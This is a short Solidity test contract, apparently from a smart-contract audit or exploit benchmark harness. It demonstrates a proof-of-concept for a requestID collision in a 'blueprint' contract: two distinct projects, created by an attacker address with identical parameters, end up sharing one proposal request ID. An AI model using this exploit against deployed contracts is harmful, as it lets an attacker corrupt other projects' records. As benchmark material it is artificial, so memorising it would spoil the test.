// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 pid1 = keccak256("collision-project-1");
        bytes32 pid2 = keccak256("collision-project-2");

        vm.startPrank(attacker);

        (bool ok1, bytes memory ret1) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)",
                pid1,
                "sameRecParam",
                "sameURL"
            )
        );
        assertTrue(ok1, "first proposal request failed");
        bytes32 req1 = abi.decode(ret1, (bytes32));

        (bool ok2, bytes memory ret2) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)",
                pid2,
                "sameRecParam",
                "sameURL"
            )
        );

        vm.stopPrank();

        assertTrue(ok2, "second proposal request reverted");
        bytes32 req2 = abi.decode(ret2, (bytes32));
        assertEq(req1, req2, "proposal request IDs did not collide");

        // Both distinct projects now share the same requestID
        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, stored2, "projects do not share colliding requestID");
    }
}

